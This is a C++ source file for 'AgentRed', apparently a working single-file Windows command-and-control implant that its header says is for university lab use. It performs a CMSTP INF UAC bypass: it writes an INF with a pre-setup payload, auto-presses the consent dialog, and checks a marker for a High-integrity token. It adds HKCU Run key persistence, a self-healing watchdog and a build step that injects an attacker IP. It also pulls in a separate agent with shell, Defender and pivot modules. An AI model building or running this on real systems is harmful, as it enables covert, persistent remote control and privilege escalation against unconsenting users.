// ============================================================================
//  standalone.cpp — AgentRed single-file C2 implant (NO DLL, NO AppInit)
//  Authorized university lab use only.
// ============================================================================
//
//  WHAT THIS IS
//  One self-contained .exe that replaces the three-file deployment chain:
//
//    red.cpp (main.exe)  →  elevation via exefile-hijack→slui + AppInit arming
//    dll.cpp (AppInit_DLLs.dll) → C2 agent (transport + all modules)
//    SAFE.cpp (SAFE.exe) → persistence watchdog / self-heal
//
//  ...with this mapping:
//
//    ELEVATION    CMSTP INF vector (files/cmstp_bypass.cpp upgraded per
//                 files/cmstp_bypass_report.md §3.7: marker verification,
//                 bounded dialog poll, shared caption constant, portable
//                 paths, unique INF, post-run cleanup, ShellExecute decoding)
//    PERSISTENCE  HKCU Run key pointing at the self-copied %APPDATA%
//                 install — NO AppInit_DLLs keys at all. The stability
//                 lesson from the VM incidents: one process, zero boot-wide
//                 injection.
//    WATCHDOG     repair loop (HKCU re-arm + agent respawn) — SAFE.cpp's
//                 role, minus everything tied to the DLL.
//    C2 AGENT     #include "dll.cpp" — reuses the ENTIRE existing agent
//                 (auth, dispatch, activity/registry/notify/shell/defender/
//                 pivot modules) verbatim. No reimplementation, no drift.
//
//  MODES
//    standalone.exe              installer: self-copy + Run key + elevate
//                                now via CMSTP (one UAC consent click needed)
//    standalone.exe /agent       runtime: single-instance mutex + C2 agent
//                                thread + internal watchdog thread (silent)
//    standalone.exe /watchdog    standalone SAFE-replacement loop
//    standalone.exe /remove      delete Run key + %APPDATA%\AgentRed copy
//    standalone.exe /help        usage
//
//  HONEST LIMITS (course-accurate, from the CMSTP report)
//  - CMSTP path needs LOCAL ADMIN GROUP + ONE consent click (secure desktop
//    is unscriptable). Result: High IL as the admin user — NOT SYSTEM.
//  - The HKCU Run key auto-starts next login at MEDIUM IL; the agent runs
//    fine there except for admin-gated modules (defender, HKLM registry).
//  - Elevation flows through cmstp's auto-elevate COM path (CMLUAUTIL);
//    behavior-based detections (cmlua call trace, cmstp children) fire
//    regardless of our string choices — see report §4.5.
//
//  BUILD (contract identical to build_dll.sh — ATTACKER_IP injected):
//    ATTACKER_IP=$(ipconfig getifaddr en0) bash build_standalone.sh
// ============================================================================

#include "dll.cpp"        // the full C2 agent (transport + modules + agent_loop)
                          // build_standalone.sh rewrites this line to "dll.gen.cpp"
#include <fstream>
#include <cstring>
#include <cctype>

namespace sa {  // "standalone" — everything new lives here; nothing below
                // collides with dll.cpp's internals.

// ---------------------------------------------------------------- helpers --
static std::string sa_getenv(const char* k) {
    const char* v = std::getenv(k);
    return v ? std::string(v) : std::string();
}

static std::string sa_self_path() {
    char buf[MAX_PATH]; GetModuleFileNameA(NULL, buf, MAX_PATH);
    return std::string(buf);
}
static std::string sa_app_dir()  { return sa_getenv("APPDATA") + "\\AgentRed"; }
static std::string sa_app_exe()  { return sa_app_dir() + "\\standalone.exe"; }

static std::string sa_temp_dir() {
    char buf[MAX_PATH]; GetTempPathA(MAX_PATH, buf); return std::string(buf);
}
static std::string sa_marker()   { return sa_temp_dir() + "agentred_proof.txt"; }
static std::string sa_inf_path() {                       // unique per run (§3.4)
    char uniq[24]; wsprintfA(uniq, "cm%04x%04x.inf",
                             GetTickCount() & 0xffff, GetCurrentProcessId() & 0xffff);
    return sa_temp_dir() + uniq;
}

static bool sa_write_file(const std::string& path, const std::string& data) {
    std::ofstream f(path.c_str(), std::ios::binary | std::ios::trunc);
    if (!f) return false;
    f << data; return f.good();
}
static std::string sa_read_file(const std::string& path) {   // context-safe (§4.1.3)
    std::ifstream f(path.c_str());
    return std::string((std::istreambuf_iterator<char>(f)),
                        std::istreambuf_iterator<char>());
}
static std::string sa_lower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    while (!s.empty() && isspace((unsigned char)s.back())) s.pop_back();
    return s;
}

// ------------------------------------------------------- elevation status --
static bool sa_is_elevated() {
    HANDLE tok = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) return false;
    TOKEN_ELEVATION el{}; DWORD cb = 0;
    BOOL ok = GetTokenInformation(tok, TokenElevation, &el, sizeof(el), &cb);
    CloseHandle(tok);
    return ok && el.TokenIsElevated;
}

// ----------------------------------------------------- persistence (HKCU) --
static const char* RUN_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char* RUN_VAL = "AgentRedLab";

static bool sa_runkey_set() {
    HKEY hk;
    if (RegCreateKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, NULL, 0,
                        KEY_SET_VALUE, NULL, &hk, NULL) != ERROR_SUCCESS)
        return false;
    std::string cmd = "\"" + sa_app_exe() + "\" /agent";
    LSTATUS st = RegSetKeyValueA(hk, NULL, RUN_VAL, REG_SZ,
                                 cmd.c_str(), (DWORD)cmd.size() + 1);
    RegCloseKey(hk);
    return st == ERROR_SUCCESS;
}
static bool sa_runkey_ok() {
    HKEY hk;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, RUN_KEY, 0, KEY_READ, &hk) != ERROR_SUCCESS)
        return false;
    char val[MAX_PATH * 2]; DWORD cb = sizeof(val), type = 0;
    LSTATUS st = RegQueryValueExA(hk, RUN_VAL, NULL, &type, (LPBYTE)val, &cb);
    RegCloseKey(hk);
    return st == ERROR_SUCCESS && sa_lower(val) ==
           sa_lower("\"" + sa_app_exe() + "\" /agent");
}
static void sa_runkey_del() {
    RegDeleteKeyValueA(HKEY_CURRENT_USER, RUN_KEY, RUN_VAL);
}

// -------------------------------------------------- single-instance guard --
static const char* MUTEX_NAME = "Local\\AgentRedStandalone";
static bool sa_acquire_single() {
    CreateMutexA(NULL, TRUE, MUTEX_NAME);
    return GetLastError() != ERROR_ALREADY_EXISTS;
}
static bool sa_agent_alive() {
    HANDLE h = OpenMutexA(SYNCHRONIZE, FALSE, MUTEX_NAME);
    if (!h) return false;
    CloseHandle(h); return true;
}

// ------------------------------------------------ CMSTP elevation (v2 PoC) --
// All §3.7 improvements applied: shared caption constant, advpack fuse with
// parameterized artifact names, bounded poll, portable paths, marker-file
// verification, ShellExecute decoding, guaranteed INF cleanup.
#ifndef SA_DIALOG_TITLE
#define SA_DIALOG_TITLE "CorpVPN"      // caption coupling — ONE source (§1.3)
#endif
#ifndef SA_ARTIFACT_NAME
#define SA_ARTIFACT_NAME "CMIGR32.EXE" // A/B experiment knob (§3.5):
                                       // -DSA_ARTIFACT_NAME='"MyApp.exe"'
#endif

static std::string sa_build_inf(const std::string& payload) {
    // The design decoded in cmstp_bypass_report.md §1.1a: RunPreSetupCommands
    // = weapon (runs elevated, pre-install); CustomDestination LDID -> fake
    // App Paths key + flag 7 (read value | missing = FATAL | never prompt)
    // = safe fuse that aborts the install AFTER the payload ran.
    std::string inf =
        "[version]\r\n"
        "Signature=$chicago$\r\n"
        "AdvancedINF=2.5\r\n\r\n"
        "[DefaultInstall]\r\n"
        "CustomDestination=CustInstDestSectionAllUsers\r\n"
        "RunPreSetupCommands=RunPreSetupCommandsSection\r\n\r\n"
        "[RunPreSetupCommandsSection]\r\n"
        + payload + "\r\n"
        "taskkill /IM cmstp.exe /F\r\n\r\n"
        "[CustInstDestSectionAllUsers]\r\n"
        "49000,49001=AllUser_LDIDSection, 7\r\n\r\n"
        "[AllUser_LDIDSection]\r\n"
        "\"HKLM\", \"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\"
        + SA_ARTIFACT_NAME + "\", \"ProfileInstallPath\", \"%UnexpectedError%\", \"\"\r\n\r\n"
        "[Strings]\r\n"
        "ServiceName=\"" SA_DIALOG_TITLE "\"\r\n"
        "ShortSvcName=\"" SA_DIALOG_TITLE "\"\r\n";
    return inf;
}

static bool sa_spawn_plain(const std::string& args) {
    std::string cl = "\"" + sa_app_exe() + "\" " + args;
    STARTUPINFOA si{}; si.cb = sizeof(si); PROCESS_INFORMATION pi{};
    BOOL ok = CreateProcessA(NULL, (LPSTR)cl.c_str(), NULL, NULL, FALSE,
                             DETACHED_PROCESS, NULL, NULL, &si, &pi);
    if (ok) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
    return ok != FALSE;
}

// Elevates `installed /agent` through cmstp /au and VERIFIES via the marker
// the elevated payload itself writes (§3.1 pattern). err receives reasons.
static bool sa_cmstp_elevate(std::string& err) {
    // Payload must be ONE line; & chains inside cmd /c (§1.2 mechanics).
    // Note: path must have no spaces for reliable INF command quoting —
    // %APPDATA%\AgentRed under C:\Users\<lab-user> satisfies this in the lab.
    std::string marker = sa_marker();
    DeleteFileA(marker.c_str());                                  // stale guard
    std::string payload =
        "cmd /c start \"\" \"" + sa_app_exe() + "\" /agent & whoami /groups > \""
        + marker + "\" 2>&1";

    std::string inf = sa_inf_path();
    if (!sa_write_file(inf, sa_build_inf(payload))) {
        err = "INF write failed (" + inf + ") — GetLastErr="
              + std::to_string(GetLastError());
        return false;
    }

    char sysDir[MAX_PATH]; GetSystemDirectoryA(sysDir, MAX_PATH);
    std::string cmstp = std::string(sysDir) + "\\cmstp.exe";
    std::string args  = "/au \"" + inf + "\"";

    HINSTANCE h = ShellExecuteA(NULL, "open", cmstp.c_str(), args.c_str(),
                                NULL, SW_HIDE);
    if ((INT_PTR)h <= 32) {   // decoded per §3.7 (was: silent `return false`)
        const char* why = (INT_PTR)h == 2  ? "INF file not found"
                        : (INT_PTR)h == 5  ? "access denied (admin group required)"
                        : (INT_PTR)h == 32 ? "cmstp.exe not found (removed SKU?)"
                        : (INT_PTR)h == 11 ? "no elevation: user declined consent"
                                           : "ShellExecute error";
        err = std::string("cmstp launch: ") + why;
        DeleteFileA(inf.c_str());
        return false;
    }

    // Bounded dialog poll (replaces Sleep(5000) race, §3.2) then blind accept.
    HWND hwnd = NULL; DWORD deadline = GetTickCount() + 15000;
    while (GetTickCount() < deadline) {
        hwnd = FindWindowA(NULL, SA_DIALOG_TITLE);
        if (hwnd) break;
        Sleep(200);
    }
    if (hwnd) {
        PostMessageA(hwnd, WM_KEYDOWN, VK_RETURN, 0);
        PostMessageA(hwnd, WM_KEYUP,   VK_RETURN, 0);
    }
    // No hwnd is NOT fatal: the user may click the dialog manually.

    bool verified = false;
    deadline = GetTickCount() + 20000;
    while (GetTickCount() < deadline) {
        std::string proof = sa_read_file(marker);
        if (proof.find("S-1-16-12288") != std::string::npos ||   // High label
            proof.find("S-1-16-16384") != std::string::npos) {   // System, future-proof
            verified = true; break;
        }
        Sleep(250);
    }

    DeleteFileA(inf.c_str());     // P0 hygiene (report §3.4/§1.7): INF must not persist
    DeleteFileA(marker.c_str());  // proof consumed
    if (!verified)
        err = "no elevated proof in 20s — consent declined, caption mismatch,"
              " or UAC policy 'Always notify' (report §6)";
    return verified;
}

// ------------------------------------------------------------- watchdog ---
// SAFE.cpp's job minus the DLL/AppInit world: keep the Run key + a live agent.
static void sa_watchdog_loop(bool respawn_agent) {
    for (;;) {
        if (!sa_runkey_ok()) sa_runkey_set();
        if (respawn_agent && !sa_agent_alive()) sa_spawn_plain("/agent");
        Sleep(30000);
    }
}

// --------------------------------------------------------------- modes ----
static void sa_msg(const std::string& title, const std::string& body) {
    MessageBoxA(NULL, body.c_str(), ("AgentRed standalone — " + title).c_str(),
                MB_OK | MB_ICONINFORMATION);
}

static int sa_mode_agent() {                    // silent runtime
    if (!sa_acquire_single()) return 0;         // already running — exit quietly
    std::thread(sa_watchdog_loop, false).detach();
    // agent_loop() is dll.cpp's own never-returning connect→retry(5s)→dispatch
    // machine (with the per-command try/catch guards). The outer loop is a
    // belt for catastrophic exceptions — mirrors red.cpp→DllMain thread role.
    for (;;) {
        try { agent_loop(); } catch (...) {}
        Sleep(3000);
    }
    return 0;
}

static int sa_mode_watchdog() {                 // separate SAFE-replacement proc
    sa_watchdog_loop(true);
    return 0;
}

static int sa_mode_install() {
    std::string self = sa_self_path();
    CreateDirectoryA(sa_getenv("APPDATA").c_str(), NULL);
    CreateDirectoryA(sa_app_dir().c_str(), NULL);

    if (sa_lower(self) != sa_lower(sa_app_exe())) {          // don't copy onto self
        if (!CopyFileA(self.c_str(), sa_app_exe().c_str(), FALSE) &&
            GetLastError() != ERROR_FILE_EXISTS) {
            sa_msg("install", "Could not stage copy to " + sa_app_exe() +
                   " — " + std::to_string(GetLastError()));
            return 1;
        }
    }
    bool runkey = sa_runkey_set();

    std::string how;
    bool ok;
    std::string err;
    if (sa_is_elevated()) {                    // already admin: skip cmstp
        ok = sa_spawn_plain("/agent");
        how = "direct (already elevated)";
        if (!ok) err = "CreateProcess failed";
    } else {
        ok = sa_cmstp_elevate(err);
        how = "CMSTP /au (consent click once)";
    }

    sa_msg("install",
           "Staged:   " + sa_app_exe() + "\n"
           "Run key:  " + (runkey ? "HKCU\\...\\Run\\AgentRedLab  (auto-start /agent at Medium on login)"
                                  : "FAILED to write Run key") + "\n"
           "Elevate:  " + how + "\n"
           "Agent:    " + (ok ? "elevated run verified (High IL proof marker OK)"
                              : "NOT verified — " + err) + "\n\n"
           "Lab notes: agent = High IL admin, NOT SYSTEM; AppInit is not used"
           " (single process, no boot-wide injection). Details:"
           " files/cmstp_bypass_report.md §0–§1.3.");
    return ok ? 0 : 1;
}

static int sa_mode_remove() {
    sa_runkey_del();
    DeleteFileA(sa_app_exe().c_str());
    RemoveDirectoryA(sa_app_dir().c_str());
    sa_msg("remove", "Run key + staged copy deleted.\n"
                     "(An already-running /agent process was NOT killed —"
                     " stop it via Task Manager; it holds the single-instance mutex.)");
    return 0;
}

static void sa_help() {
    sa_msg("help",
        "standalone.exe            install: stage + Run key + elevate now (CMSTP)\n"
        "standalone.exe /agent     run C2 agent (single instance, silent)\n"
        "standalone.exe /watchdog  persistence repair loop (SAFE.exe replacement)\n"
        "standalone.exe /remove    delete Run key + staged copy\n"
        "\nC2 host/port/token come from the build-time injection and the\n"
        "dll.cpp defaults (C2_HOST/C2_PORT/C2_TOKEN env overrides apply).");
}

} // namespace sa

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR lpCmdLine, int) {
    std::string a = sa::sa_lower(lpCmdLine ? lpCmdLine : "");
    if (a == "/agent")                 return sa::sa_mode_agent();
    if (a == "/watchdog")              return sa::sa_mode_watchdog();
    if (a == "/remove")                return sa::sa_mode_remove();
    if (a == "/help" || a == "-h")  { sa::sa_help();       return 0; }
    return sa::sa_mode_install();       // default: installer
}
